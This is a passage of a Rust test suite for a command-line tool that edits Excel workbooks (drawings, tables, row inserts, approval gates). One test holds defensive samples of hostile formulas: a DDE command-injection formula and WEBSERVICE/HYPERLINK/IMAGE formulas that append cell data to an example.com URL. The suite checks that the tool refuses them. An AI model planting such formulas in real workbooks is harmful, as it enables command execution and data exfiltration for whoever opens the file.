        String::from_utf8(files(store, "drawing.xlsx")["content/構成.yml"].clone()).unwrap()
    };
    let delete = |number: u32, id: &str, expected: bool| {
        cli(
            &store,
            &[
                "drawings",
                "delete",
                "drawing.xlsx",
                "--sheet",
                "構成",
                "--drawing",
                &format!("xl/drawings/drawing1.xml#{number}"),
                "--id",
                id,
                "--reason",
                "図形を削除",
            ],
            expected,
        )
    };
    // The text of a shape edited before it is deleted.
    let edited = values(
        &store,
        "drawing.xlsx",
        false,
        json!([{"sheet":"構成","shape":"xl/drawings/drawing1.xml#6","before":"サーバ","after":"APサーバ"}]),
        true,
    );
    assert_eq!(edited["ok"], true, "{edited}");
    // A shape a connector joins stays until the connector goes.
    let refused = delete(6, "server", false);
    assert_eq!(refused["error"]["code"], "invalid_operation", "{refused}");
    assert_eq!(
        refused["error"]["joined_connectors"],
        json!(["xl/drawings/drawing1.xml#7"]),
        "{refused}"
    );
    assert!(
        refused["error"]["next_actions"][0]
            .as_str()
            .unwrap()
            .contains("--drawing xl/drawings/drawing1.xml#7"),
        "{refused}"
    );
    let line = delete(7, "line", true);
    assert_eq!(line["state"], "written", "{line}");
    assert!(line.get("deleted_text").is_none(), "{line}");
    let server = delete(6, "server", true);
    assert_eq!(
        server["deleted_text"],
        json!([{"drawing":"xl/drawings/drawing1.xml#6","text":"サーバ"}]),
        "{server}"
    );
    assert!(!page(&store).contains("サーバ"), "{}", page(&store));
    // A group goes with the shape it holds.
    let group = delete(8, "group", true);
    assert_eq!(
        group["deleted_text"],
        json!([{"drawing":"xl/drawings/drawing1.xml#9","text":"内側"}]),
        "{group}"
    );
    assert!(
        !page(&store).contains("内側") && page(&store).contains("利用者"),
        "{}",
        page(&store)
    );
    let candidate = export(&store, "drawing.xlsx", "deleted.xlsx");
    let drawing = part_text(&candidate, "xl/drawings/drawing1.xml");
    for (id, kept) in [
        ("2", true),
        ("6", false),
        ("7", false),
        ("8", false),
        ("9", false),
    ] {
        assert_eq!(
            drawing.contains(&format!(r#"cNvPr id="{id}""#)),
            kept,
            "{id}: {drawing}"
        );
    }
    // Taken back, the shape shows its text as it was edited.
    cli(
        &store,
        &["operations", "remove", "drawing.xlsx", "--id", "group"],
        true,
    );
    assert!(page(&store).contains("内側"), "{}", page(&store));
    let restored = cli(
        &store,
        &["operations", "remove", "drawing.xlsx", "--id", "server"],
        true,
    );
    assert_eq!(restored["restored_values"], 1, "{restored}");
    assert!(page(&store).contains("APサーバ"), "{}", page(&store));
    let candidate = export(&store, "drawing.xlsx", "restored.xlsx");
    let drawing = part_text(&candidate, "xl/drawings/drawing1.xml");
    assert!(
        drawing.contains("APサーバ")
            && drawing.contains("内側")
            && !drawing.contains("Connector 7"),
        "{drawing}"
    );
}

/// `documents drawings place --width --height` sizes an object in points
/// from its top left corner, where it is or at the cell given: it keeps
/// that size whatever the cells under it are, and moves with the cell of
/// its corner when rows are inserted after.
#[test]
fn drawings_are_sized_in_points_from_their_corner() {
    let (_temp, store) = project_bytes("drawing.xlsx", &drawing_sheet(), true);
    let place = |args: &[&str], expected: bool| {
        let mut all = vec![
            "drawings",
            "place",
            "drawing.xlsx",
            "--sheet",
            "構成",
            "--reason",
            "大きさを指定",
        ];
        all.extend(args);
        cli(&store, &all, expected)
    };
    let drawing = "xl/drawings/drawing1.xml#2";
    let sized = place(
        &["--drawing", drawing, "--width", "150", "--height", "40.5"],
        true,
    );
    assert_eq!(sized["state"], "written", "{sized}");
    assert_eq!(
        sized["operation"]["size"],
        json!({"width":150.0,"height":40.5}),
        "{sized}"
    );
    // The connector joined to it keeps its place and is named.
    assert_eq!(
        sized["joined_connectors"],
        json!(["xl/drawings/drawing1.xml#7"]),
        "{sized}"
    );
    // A group is sized from the cell given.
    place(
        &[
            "--drawing",
            "xl/drawings/drawing1.xml#8",
            "--from",
            "J8",
            "--width",
            "100",
            "--height",
            "30",
        ],
        true,
    );
    // A size stands apart from a far corner and from a placement.
    for args in [
        vec![
            "--drawing",
            drawing,
            "--from",
            "B2",
            "--to",
            "D5",
            "--width",
            "10",
            "--height",
            "10",
        ],
        vec![
            "--drawing",
            drawing,
            "--width",
            "10",
            "--height",
            "10",
            "--placement",
            "twoCell",
        ],
        vec!["--drawing", drawing, "--width", "10"],
    ] {
        let refused = place(&args, false);
        assert_eq!(refused["error"]["code"], "invalid_arguments", "{refused}");
    }
    let refused = place(
        &["--drawing", drawing, "--width", "0", "--height", "10"],
        false,
    );
    assert_eq!(refused["error"]["code"], "invalid_operation", "{refused}");
    cli(
        &store,
        &[
            "rows",
            "insert",
            "drawing.xlsx",
            "--sheet",
            "構成",
            "--after",
            "1",
            "--count",
            "2",
            "--reason",
            "行を追加",
        ],
        true,
    );
    let candidate = export(&store, "drawing.xlsx", "sized.xlsx");
    let xml = part_text(&candidate, "xl/drawings/drawing1.xml");
    // 150 x 40.5 points from B2, moved two rows down with its cell.
    assert!(
        xml.contains(r#"<xdr:oneCellAnchor><xdr:from><xdr:col>1</xdr:col><xdr:colOff>0</xdr:colOff><xdr:row>3</xdr:row><xdr:rowOff>0</xdr:rowOff></xdr:from><xdr:ext cx="1905000" cy="514350"/><xdr:sp macro="" textlink=""><xdr:nvSpPr><xdr:cNvPr id="2""#),
        "{xml}"
    );
    assert!(
        xml.contains(r#"<xdr:oneCellAnchor><xdr:from><xdr:col>9</xdr:col><xdr:colOff>0</xdr:colOff><xdr:row>9</xdr:row><xdr:rowOff>0</xdr:rowOff></xdr:from><xdr:ext cx="1270000" cy="381000"/><xdr:grpSp>"#)
            && xml.contains(r#"<a:xfrm><a:off x="0" y="0"/><a:ext cx="1270000" cy="381000"/><a:chOff x="0" y="0"/><a:chExt cx="100" cy="100"/></a:xfrm>"#),
        "{xml}"
    );
    // The others stay as they were, moved with their cells.
    assert_eq!(xml.matches("<xdr:twoCellAnchor>").count(), 2, "{xml}");
    let written = Workbook::from_bytes(fs::read(&candidate).unwrap()).unwrap();
    let drawings = written.sheets[0]["drawings"].as_array().unwrap();
    assert_eq!(
        drawings[0]["anchor"]["kind"], "oneCellAnchor",
        "{drawings:?}"
    );
    assert_eq!(drawings[0]["text"], "利用者");
}

/// `documents tables add` lays a table of headings and values with its
/// lines: below the sheet's last value in rows added for it, refused where
/// its place holds values unless room is made, and with the formats of
/// another table when one is named.
#[test]
fn tables_are_laid_with_their_values_and_lines() {
    let (_temp, store) = project_bytes("layout.xlsx", &layout_book(), true);
    fs::write(
        store.root.join("table.yml"),
        "columns: [品名, 数量, 備考]\nrows:\n  - [りんご, 2, 国産]\n  - [みかん, 10.5, null]\n",
    )
    .unwrap();
    let add = |args: &[&str], expected: bool| {
        let mut all = vec![
            "tables",
            "add",
            "layout.xlsx",
            "--sheet",
            "概要",
            "--values",
            "table.yml",
            "--reason",
            "表を追加",
        ];
        all.extend(args);
        cli(&store, &all, expected)
    };
    let before = files(&store, "layout.xlsx");
    // A place holding values is refused with what it holds and a free one.
    let refused = add(&["--at", "A3"], false);
    assert_eq!(refused["error"]["code"], "range_occupied", "{refused}");
    assert_eq!(refused["error"]["free_at"], "A7", "{refused}");
    // The refusal writes out the commands that go on from it.
    let next = refused["error"]["next_actions"].as_array().unwrap();
    assert!(
        next[0].as_str().unwrap().contains("--at A7")
            && next[1].as_str().unwrap().ends_with("--at A3 --make-room"),
        "{refused}"
    );
    assert!(
        refused["error"]["cells"]
            .as_array()
            .unwrap()
            .contains(&json!("A3")),
        "{refused}"
    );
    let planned = add(&["--at", "A8", "--dry-run"], true);
    assert_eq!(planned["state"], "planned", "{planned}");
    assert_eq!(files(&store, "layout.xlsx"), before);
    // Below the last value, rows are added for the table.
    let added = add(&["--at", "A8", "--id", "items"], true);
    assert_eq!(added["state"], "written", "{added}");
    assert_eq!(added["room"], "rows_added_below", "{added}");
    assert_eq!(added["table"]["range"], "A8:C10", "{added}");
    assert_eq!(added["values"], 8, "{added}");
    assert_eq!(
        add(&["--at", "A8", "--id", "items"], true)["state"],
        "unchanged"
    );
    // Room is made where the place holds values, and the formats of the
    // first table are taken.
    let made = add(
        &[
            "--at",
            "A3",
            "--make-room",
            "--like",
            "A8:C9",
            "--id",
            "upper",
        ],
        true,
    );
    assert_eq!(made["room"], "rows_inserted", "{made}");
    assert_eq!(made["inserted_rows"], json!({"first":3,"last":6}), "{made}");
    // Without an ID, the operations of each table take a base of their own;
    // a wider table takes the last column's format for the columns past.
    fs::write(
        store.root.join("wide.yml"),
        "columns: [A, B, C]
rows:
  - [1, 2, 3]
",
    )
    .unwrap();
    for (at, base) in [("A20", "table-1"), ("A24", "table-2")] {
        let more = cli(
            &store,
            &[
                "tables",
                "add",
                "layout.xlsx",
                "--sheet",
                "概要",
                "--values",
                "wide.yml",
                "--at",
                at,
                "--like",
                "A3:B4",
                "--reason",
                "表を追加",
            ],
            true,
        );
        assert_eq!(more["operations"][0], format!("{base}-rows"), "{more}");
    }
    assert_eq!(made["table"]["range"], "A3:C5", "{made}");
    let candidate = export(&store, "layout.xlsx", "tables.xlsx");
    let written = cells(fs::read(&candidate).unwrap(), "概要");
    for (address, value) in [
        ("A3", json!("品名")),
        ("B4", json!(2)),
        ("B5", json!(10.5)),
        ("C4", json!("国産")),
        // What was at row 3 moved below the table and a blank row.
        ("A7", json!("名称")),
        ("C7", json!("備考")),
        // The first table, four rows further down.
        ("A12", json!("品名")),
        ("A14", json!("みかん")),
    ] {
        assert_eq!(written.get(address), Some(&value), "{address}: {written:?}");
    }
    assert!(!written.contains_key("C5"), "{written:?}");
    // Headings are bold and filled, and every cell of the tables has its
    // four lines.
    for address in ["A3", "C3", "A12", "C12"] {
        let (sides, filled) = drawn(&candidate, address);
        assert_eq!((sides.as_str(), filled), ("LRTB", true), "{address}");
    }
    for address in ["A4", "B5", "C5", "A13", "C14"] {
        let (sides, filled) = drawn(&candidate, address);
        assert_eq!((sides.as_str(), filled), ("LRTB", false), "{address}");
    }
    for address in ["A20", "C20", "C21", "A25", "C25"] {
        assert_eq!(drawn(&candidate, address).0, "LRTB", "{address}");
    }
    // The blank row between keeps no lines.
    assert_eq!(drawn(&candidate, "A6").0, "", "A6");
}

/// `documents tables convert` makes a range an Excel table by its heading
/// row: the table is named, grows with a row inserted inside it after, and
/// a range holding merged cells, another table or a heading that is no
/// text is refused.
#[test]
fn ranges_are_made_excel_tables() {
    let (_temp, store) = project_bytes("layout.xlsx", &layout_book(), true);
    fs::write(
        store.root.join("table.yml"),
        "columns: [品名, 数量, 備考]\nrows:\n  - [りんご, 2, 国産]\n  - [みかん, 10.5, null]\n",
    )
    .unwrap();
    cli(
        &store,
        &[
            "tables",
            "add",
            "layout.xlsx",
            "--sheet",
            "概要",
            "--values",
            "table.yml",
            "--at",
            "A8",
            "--id",
            "items",
            "--reason",
            "表を追加",
        ],
        true,
    );
    let convert = |args: &[&str], expected: bool| {
        let mut all = vec![
            "tables",
            "convert",
            "layout.xlsx",
            "--sheet",
            "概要",
            "--reason",
            "テーブルにする",
        ];
        all.extend(args);
        cli(&store, &all, expected)
    };
    // Merged cells, a heading that is no text and a bad name are refused.
    for (args, told) in [
        (vec!["--range", "A4:B6"], "merged"),
        (vec!["--range", "A9:C10"], "heading"),
        (vec!["--range", "A8:C10", "--name", "B2"], "table name"),
        (vec!["--range", "A8:C10", "--style", "Fancy"], "style"),
    ] {
        let refused = convert(&args, false);
        assert!(refused.to_string().contains(told), "{told}: {refused}");
    }
    let made = convert(
        &["--range", "A8:C10", "--name", "Items", "--id", "listed"],
        true,
    );
    assert_eq!(made["state"], "written", "{made}");
    // A cell is in one table.
    let refused = convert(&["--range", "A8:B10"], false);
    assert!(refused.to_string().contains("one table"), "{refused}");
    // A row inserted inside the table after is one of its rows.
    cli(
        &store,
        &[
            "rows",
            "insert",
            "layout.xlsx",
            "--sheet",
            "概要",
            "--after",
            "items-rows-4",
            "--count",
            "1",
            "--reason",
            "行を追加",
        ],
        true,
    );
    let candidate = export(&store, "layout.xlsx", "listed.xlsx");
    let table = part_text(&candidate, "xl/tables/table1.xml");
    assert!(
        table.contains(r#"id="1" name="Items" displayName="Items" ref="A8:C11""#)
            && table.contains(r#"<autoFilter ref="A8:C11"/>"#)
            && table.contains(r#"<tableColumns count="3"><tableColumn id="1" name="品名"/><tableColumn id="2" name="数量"/><tableColumn id="3" name="備考"/></tableColumns>"#)
            && table.contains(r#"<tableStyleInfo name="TableStyleMedium2""#),
        "{table}"
    );
    let sheet = part_text(&candidate, "xl/worksheets/sheet1.xml");
    assert!(
        sheet.contains(r#"<tableParts count="1"><tablePart "#),
        "{sheet}"
    );
    let types = part_text(&candidate, "[Content_Types].xml");
    assert!(
        types.contains(r#"PartName="/xl/tables/table1.xml""#),
        "{types}"
    );
    let written = Workbook::from_bytes(fs::read(&candidate).unwrap()).unwrap();
    assert_eq!(
        written.sheets[0]["tables"].as_array().map(Vec::len),
        Some(1),
        "{}",
        written.sheets[0]["tables"]
    );
}

/// `documents edit --steps` runs edit commands as the steps of one file: a
/// step takes a value from the result of an earlier one, values are edited
/// without a request of their own, and the steps are written together; a
/// step refused names itself and leaves the document as it was.
#[test]
fn steps_are_written_together_or_not_at_all() {
    let (_temp, store) = project_bytes("layout.xlsx", &layout_book(), true);
    fs::write(
        store.root.join("table.yml"),
        "columns: [品名, 数量]\nrows:\n  - [りんご, 2]\n  - [みかん, 10]\n",
    )
    .unwrap();
    let edit = |steps: &str, more: &[&str], expected: bool| {
        fs::write(store.root.join("steps.yml"), steps).unwrap();
        let mut args = vec!["edit", "layout.xlsx", "--steps", "steps.yml"];
        args.extend(more);
        cli(&store, &args, expected)
    };
    let before = files(&store, "layout.xlsx");
    let steps = "steps:
  - command: tables add
    sheet: 概要
    at: A8
    values: table.yml
    reason: 表を追加
  - command: tables convert
    sheet: 概要
    range: $1.table.range
    name: Items
    reason: テーブルにする
  - command: drawings add
    sheet: 概要
    from: E2
    to: G4
    text: 注記
    bold: true
    font_size: 12
    reason: 注記を追加
  - command: values
    reason: 見出しを直す
    edits:
      - {sheet: 概要, cell: A1, before: 概要, after: 概要（改）}
";
    // A step refused names itself and its refusal, and nothing is recorded.
    let refused = edit(
        &steps.replace("range: $1.table.range", "range: A4:B6"),
        &[],
        false,
    );
    assert_eq!(refused["error"]["code"], "step_failed", "{refused}");
    assert_eq!(refused["error"]["step"], 2, "{refused}");
    assert_eq!(refused["error"]["completed"], 1, "{refused}");
    assert!(
        refused["error"]["error"]["message"]
            .as_str()
            .unwrap()
            .contains("merged"),
        "{refused}"
    );
    assert_eq!(files(&store, "layout.xlsx"), before);
    // An option the command does not take is told with those it takes.
    let refused = edit(&steps.replace("font_size", "size"), &[], false);
    assert_eq!(refused["error"]["step"], 3, "{refused}");
    assert!(
        refused["error"]["error"]["accepted"]
            .as_array()
            .unwrap()
            .contains(&json!("font_size")),
        "{refused}"
    );
    let refused = edit(
        &steps.replace("$1.table.range", "$1.table.cells"),
        &[],
        false,
    );
    assert_eq!(
        refused["error"]["error"]["code"], "invalid_reference",
        "{refused}"
    );
    // A file a step names that is not there tells where relative paths are
    // read from.
    let refused = edit(
        &steps.replace("values: table.yml", "values: work/table.yml"),
        &[],
        false,
    );
    assert!(
        refused["error"]["error"]["paths"]
            .as_str()
            .is_some_and(|paths| paths.contains("relative path")),
        "{refused}"
    );
    assert_eq!(files(&store, "layout.xlsx"), before);
    let planned = edit(steps, &["--dry-run"], true);
    assert_eq!(planned["state"], "planned", "{planned}");
    assert_eq!(planned["steps"].as_array().unwrap().len(), 4, "{planned}");
    assert!(
        planned["steps"]
            .as_array()
            .unwrap()
            .iter()
            .all(|step| step["state"] != "written"),
        "{planned}"
    );
    assert_eq!(files(&store, "layout.xlsx"), before);
    let written = edit(steps, &[], true);
    assert_eq!(written["state"], "written", "{written}");
    assert_eq!(written["steps"][0]["table"]["range"], "A8:B10", "{written}");
    assert_eq!(
        written["steps"][1]["operation"]["range"], "A8:B10",
        "{written}"
    );
    assert_eq!(written["check"]["state"], "needs_review", "{written}");
    let candidate = export(&store, "layout.xlsx", "steps.xlsx");
    let values = cells(fs::read(&candidate).unwrap(), "概要");
    assert_eq!(values.get("A1"), Some(&json!("概要（改）")), "{values:?}");
    assert_eq!(values.get("B10"), Some(&json!(10)), "{values:?}");
    let table = part_text(&candidate, "xl/tables/table1.xml");
    assert!(
        table.contains(r#"name="Items""#) && table.contains(r#"ref="A8:B10""#),
        "{table}"
    );
    let drawing = part_text(&candidate, "xl/drawings/drawing1.xml");
    assert!(
        drawing.contains("<a:t>注記</a:t>") && drawing.contains(r#"sz="1200" b="1""#),
        "{drawing}"
    );
}

/// A value edit names a cell of an Excel sheet where it is shown now, after
/// the rows inserted before: a cell of the original and a cell of an
/// inserted row.
#[test]
fn values_name_cells_where_they_are_shown() {
    let (_temp, store) = project_bytes("layout.xlsx", &layout_book(), true);
    cli(
        &store,
        &[
            "rows",
            "insert",
            "layout.xlsx",
            "--sheet",
            "概要",
            "--after",
            "1",
            "--count",
            "2",
            "--id",
            "top",
            "--reason",
            "行を追加",
        ],
        true,
    );
    // The cell that was A3 is shown at A5 now.
    let edited = values(
        &store,
        "layout.xlsx",
        false,
        json!([
            {"sheet":"概要","cell":"A5","before":"名称","after":"名前"},
            {"sheet":"概要","cell":"A2","before":null,"after":"新規"},
            // A formula given so reads the cells where they are shown.
            {"sheet":"概要","cell":"B2","before":null,"after":"=A5&A6","formula":true}
        ]),
        true,
    );
    assert_eq!(edited["state"], "written", "{edited}");
    // An address read before the insertion names another cell now, which
    // the refusal tells with where that cell is shown.
    let refused = values(
        &store,
        "layout.xlsx",
        false,
        json!([{"sheet":"概要","cell":"A3","before":"名称","after":"名前"}]),
        false,
    );
    assert_eq!(refused["error"]["code"], "before_mismatch", "{refused}");
    assert_eq!(refused["error"]["moved"]["shown_at"], "A5", "{refused}");
    let candidate = export(&store, "layout.xlsx", "shown.xlsx");
    let written = cells(fs::read(&candidate).unwrap(), "概要");
    assert_eq!(written.get("A5"), Some(&json!("名前")), "{written:?}");
    assert_eq!(written.get("A2"), Some(&json!("新規")), "{written:?}");
    assert_eq!(formula_at(&candidate, "B2").as_deref(), Some("A5&A6"));
}

/// `documents tables append` adds records under the last record of a table,
/// their values named by its headings: the formula of the last record goes
/// down into the column no value is given for, what is below the table
/// moves down, and a heading the table has not is refused with its own.
#[test]
fn records_are_added_by_the_headings_of_their_table() {
    let (_temp, store) = project_bytes("price.xlsx", &price_book(), true);
    let append = |records: &str, more: &[&str], expected: bool| {
        fs::write(store.root.join("records.yml"), records).unwrap();
        let mut args = vec![
            "tables",
            "append",
            "price.xlsx",
            "--sheet",
            "価格",
            "--header",
            "A1:D1",
            "--values",
            "records.yml",
            "--reason",
            "品目を追加",
        ];
        args.extend(more);
        cli(&store, &args, expected)
    };
    let refused = append("- {品目: もも, 個数: 4}\n", &[], false);
    assert_eq!(refused["error"]["code"], "unknown_heading", "{refused}");
    assert_eq!(
        refused["error"]["headings"],
        json!(["品目", "数量", "単価", "金額"]),
        "{refused}"
    );
    let before = files(&store, "price.xlsx");
    let records = "- {品目: もも, 数量: 4, 単価: 200}\n- {単価: 80, 品目: なし, 数量: 5}\n";
    let planned = append(records, &["--dry-run"], true);
    assert_eq!(planned["state"], "planned", "{planned}");
    assert_eq!(files(&store, "price.xlsx"), before);
    let added = append(records, &["--id", "more"], true);
    assert_eq!(added["state"], "written", "{added}");
    assert_eq!(added["range"], "A5:D6", "{added}");
    assert_eq!(added["formulas_carried"], json!(["金額"]), "{added}");
    assert_eq!(
        append(records, &["--id", "more"], true)["state"],
        "unchanged"
    );
    let candidate = export(&store, "price.xlsx", "appended.xlsx");
    let written = cells(fs::read(&candidate).unwrap(), "価格");
    for (address, value) in [
        ("A5", json!("もも")),
        ("B5", json!(4)),
        ("C6", json!(80)),
        ("A6", json!("なし")),
        // The note under the table moved down with its blank row.
        ("A8", json!("備考")),
    ] {
        assert_eq!(written.get(address), Some(&value), "{address}: {written:?}");
    }
    assert_eq!(formula_at(&candidate, "D5").as_deref(), Some("B5*C5"));
    assert_eq!(formula_at(&candidate, "D6").as_deref(), Some("B6*C6"));
    assert_eq!(formula_at(&candidate, "D4").as_deref(), Some("B4*C4"));
    // The formulas carried are one record, by the command that ran.
    let report: Value =
        serde_json::from_slice(&fs::read(candidate.with_extension("xlsx.report.json")).unwrap())
            .unwrap();
    let records = report["value_edits"].as_array().unwrap();
    assert_eq!(records.len(), 1, "{report}");
    assert_eq!(records[0]["actor"], "documents tables append", "{report}");
    assert_eq!(records[0]["edits"].as_array().unwrap().len(), 2, "{report}");
}

/// A table laid out on a grid names its headings in merged cells, which may
/// reach down over two rows: each record's value goes in the first cell of
/// its heading, the records start under the headings' last row, and the new
/// record gets the merges of the record above. A header range starting
/// inside a merged heading reads that heading.
#[test]
fn records_are_added_under_merged_headings() {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    for (range, heading) in [("A1:B2", "No"), ("C1:F2", "名称"), ("G1:H2", "区分")] {
        sheet.merge(range, heading, HEAD);
    }
    for row in 3..=4 {
        for (columns, value) in [("A", "B"), ("C", "F"), ("G", "H")].iter().zip([
            (row - 2).to_string(),
            format!("名称{row}"),
            "仕様".to_owned(),
        ]) {
            sheet.merge(
                &format!("{}{row}:{}{row}", columns.0, columns.1),
                &value,
                BODY,
            );
        }
    }
    let (_temp, store) = project_bytes("grid.xlsx", &workbook(vec![("表".into(), sheet)]), true);
    fs::write(
        store.root.join("records.yml"),
        "- {No: 3, 名称: 追加, 区分: 性能}\n",
    )
    .unwrap();
    let added = cli(
        &store,
        &[
            "tables",
            "append",
            "grid.xlsx",
            "--sheet",
            "表",
            "--header",
            "B1:H1",
            "--values",
            "records.yml",
            "--reason",
            "記録を追加",
        ],
        true,
    );
    assert_eq!(added["headings"], json!(["No", "名称", "区分"]), "{added}");
    let candidate = export(&store, "grid.xlsx", "grid.xlsx");
    let written = cells(fs::read(&candidate).unwrap(), "表");
    for (address, value) in [
        ("A5", json!(3)),
        ("C5", json!("追加")),
        ("G5", json!("性能")),
    ] {
        assert_eq!(written.get(address), Some(&value), "{address}: {written:?}");
    }
    let book = Workbook::from_bytes(fs::read(&candidate).unwrap()).unwrap();
    let merges: Vec<&str> = book.sheets[0]["merges"]
        .as_array()
        .unwrap()
        .iter()
        .map(|merge| merge.as_str().unwrap())
        .collect();
    for merge in ["A5:B5", "C5:F5", "G5:H5"] {
        assert!(merges.contains(&merge), "{merge} not in {merges:?}");
    }
}

/// A formula given with an inserted row names the cells where they are
/// once the row is in, and moves with the rows inserted after it.
#[test]
fn formulas_given_with_inserted_rows_read_the_cells_as_inserted() {
    let (_temp, store) = project_bytes("price.xlsx", &price_book(), true);
    fs::write(
        store.root.join("row.yml"),
        "- {A: もも, B: 4, C: 200, D: {formula: \"=B5*C5\"}}\n",
    )
    .unwrap();
    let insert = |after: &str, values: Option<&str>| {
        let mut args = vec![
            "rows",
            "insert",
            "price.xlsx",
            "--sheet",
            "価格",
            "--after",
            after,
            "--reason",
            "行を追加",
        ];
        match values {
            Some(file) => args.extend(["--values", file]),
            None => args.extend(["--count", "1"]),
        }
        cli(&store, &args, true)
    };
    insert("4", Some("row.yml"));
    let candidate = export(&store, "price.xlsx", "inserted.xlsx");
    assert_eq!(formula_at(&candidate, "D5").as_deref(), Some("B5*C5"));
    assert_eq!(formula_at(&candidate, "D4").as_deref(), Some("B4*C4"));
    // A row inserted above moves the formula with its cells.
    insert("1", None);
    let candidate = export(&store, "price.xlsx", "moved.xlsx");
    assert_eq!(formula_at(&candidate, "D6").as_deref(), Some("B6*C6"));
    assert_eq!(formula_at(&candidate, "D5").as_deref(), Some("B5*C5"));
}

/// What reaches outside the workbook when it is opened or clicked (a formula
/// of another workbook, a DDE link, a fetching function, a link to a URL) is
/// refused before anything is saved, until the project configuration allows
/// it; links inside the workbook and formulas that stay in it are written.
#[test]
fn edits_reaching_outside_the_document_are_refused_until_the_project_allows_them() {
    let (_temp, store) = project_bytes("grid.xlsx", &grid_book(), true);
    let config = fs::read_to_string(store.root.join(".arp/config.yml")).unwrap();
    assert!(config.contains("external_references: refuse"), "{config}");
    let before = files(&store, "grid.xlsx");
    let link = |target: &[&str], expected: bool| {
        let mut args = vec![
            "links",
            "set",
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--reason",
            "設定",
            "--range",
            "B2",
        ];
        args.extend(target);
        cli(&store, &args, expected)
    };
    let formula = |cell: &str, after: &str, expected: bool| {
        values(
            &store,
            "grid.xlsx",
            false,
            json!([{"sheet":"一覧","cell":cell,"before":null,"after":after,"formula":true}]),
            expected,
        )
    };
    let outside = [
        "=_xlfn.WEBSERVICE(\"https://example.com/?q=\"&C2)",
        "=[1]Sheet1!A1",
        "='C:\\share\\[other.xlsx]Sheet1'!A1",
        "=cmd|'/c calc'!A1",
        "=HYPERLINK(\"https://example.com/\"&C2,\"open\")",
        "=_xlfn.IMAGE(\"https://example.com/\"&C2)",
    ];

    let refused = link(&["--url", "https://example.com/item"], false);
    let message = refused["error"]["message"].as_str().unwrap();
    assert!(
        message.contains("https://example.com/item") && message.contains("external_references"),
        "{refused}"
    );
    for after in outside {
        let refused = formula("D2", after, false);
        let message = refused["error"].to_string();
        assert!(
            message.contains("external_references"),
            "{after}: {refused}"
        );
    }
    fs::write(
        store.root.join("rows.yml"),
        "- {A: 9, B: 品目X, C: {formula: \"=_xlfn.WEBSERVICE(B2)\"}}\n",
    )
    .unwrap();
    let insert = [
        "rows",
        "insert",
        "grid.xlsx",
        "--sheet",
        "一覧",
        "--after",
        "4",
        "--values",
        "rows.yml",
        "--id",
        "ins",
        "--reason",
        "行を追加",
    ];
    let refused = cli(&store, &insert, false);
    assert!(
        refused["error"].to_string().contains("external_references"),
        "{refused}"
    );
    assert_eq!(
        files(&store, "grid.xlsx"),
        before,
        "a refusal saves nothing"
    );

    // Inside the workbook, both are written as before.
    link(&["--location", "一覧!A1"], true);
    assert_eq!(formula("D2", "=C2+C3", true)["state"], "written");

    crate::support::configure(&store.root, "external_references", json!("allow"));
    link(&["--url", "https://example.com/item"], true);
    assert_eq!(formula("D3", outside[0], true)["state"], "written");
    cli(&store, &insert, true);
}

/// Where the project asks for a person's approval, apply writes nothing
/// until the document as it is has one; the approval command is refused away
/// from a terminal, an edit after the approval leaves the document
/// unapproved, and the apply an approval allows uses it up.
#[test]
fn apply_waits_for_a_persons_approval_where_the_project_asks_for_one() {
    let (_temp, store) = project_bytes("grid.xlsx", &grid_book(), true);
    let config = fs::read_to_string(store.root.join(".arp/config.yml")).unwrap();
    assert!(config.contains("apply_approval: reviewer"), "{config}");
    crate::support::configure(&store.root, "apply_approval", json!("person"));
    let original = store.root.join("docs/grid.xlsx");
    let before = fs::read(&original).unwrap();
    let edit = |before: Value, after: i64| {
        values(
            &store,
            "grid.xlsx",
            false,
            json!([{"sheet":"一覧","cell":"D2","before":before,"after":after}]),
            true,
        )
    };
    let apply = |expected: bool| {
        cli(
            &store,
            &[
                "apply",
                "grid.xlsx",
                "--reviewer",
                "fixture",
                "--reason",
                "fixture",
                "--layout-reviewed",
            ],
            expected,
        )
    };
    let approvals = || {
        fs::read_dir(store.root.join(".arp/approvals"))
            .map(|entries| entries.count())
            .unwrap_or(0)
    };

    edit(Value::Null, 120);
    export(&store, "grid.xlsx", "grid.xlsx");
    let refused = apply(false);
    assert_eq!(refused["error"]["code"], "approval_required", "{refused}");
    assert!(
        refused["error"]["message"]
            .as_str()
            .unwrap()
            .contains("no approval is recorded"),
        "{refused}"
    );

    // The command is a person's: a process without a terminal is refused.
    let refused = cli(
        &store,
        &["approve", "grid.xlsx", "--approved-by", "agent"],
        false,
    );
    assert_eq!(
        refused["error"]["code"], "approval_needs_a_person",
        "{refused}"
    );
    assert_eq!(approvals(), 0);

    // An approval is of the document as it was: edited after, it is not approved.
    store.approve("grid.xlsx", "山田").unwrap();
    edit(json!(120), 130);
    export(&store, "grid.xlsx", "grid-2.xlsx");
    let refused = apply(false);
    assert!(
        refused["error"]["message"]
            .as_str()
            .unwrap()
            .contains("changed after it was approved"),
        "{refused}"
    );
    assert_eq!(fs::read(&original).unwrap(), before, "nothing is written");

    store.approve("grid.xlsx", "山田").unwrap();
    assert_eq!(approvals(), 1);
    let applied = apply(true);
    assert_eq!(applied["state"], "adopted", "{applied}");
    assert_ne!(fs::read(&original).unwrap(), before);
    assert!(
        !store.root.join(".arp/approvals").exists(),
        "the approval is used up and its folder removed"
    );

    // The next change needs its own approval.
    edit(json!(130), 140);
    export(&store, "grid.xlsx", "grid-3.xlsx");
    assert_eq!(apply(false)["error"]["code"], "approval_required");
}

#[test]
fn inserted_rows_name_the_headings_of_the_columns_they_leave_empty() {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    sheet.put("A1", "■定義", BODY);
    // A heading over two rows, then records whose last row is ruled apart.
    sheet.merge("A2:B3", "No", HEAD);
    sheet.merge("C2:D3", "名称", HEAD);
    sheet.merge("E2:F2", "桁数", HEAD);
    sheet.put("E3", "整数部", HEAD);
    sheet.put("F3", "小数部", HEAD);
    sheet.merge("G2:H3", "備考", HEAD);
    for row in 4..=5 {
        sheet.put(&format!("A{row}"), &(row - 3).to_string(), BODY);
        sheet.put(&format!("C{row}"), &format!("名称{row}"), BODY);
        sheet.put(&format!("E{row}"), "8", BODY);
        sheet.put(&format!("G{row}"), "記録の備考", BODY);
    }
    let (_temp, store) = project_bytes("grid.xlsx", &workbook(vec![("表".into(), sheet)]), true);
    let insert = |values: &str| {
        fs::write(store.root.join("row.yml"), values).unwrap();
        cli(
            &store,
            &[
                "rows",
                "insert",
                "grid.xlsx",
                "--sheet",
                "表",
                "--after",
                "5",
                "--values",
                "row.yml",
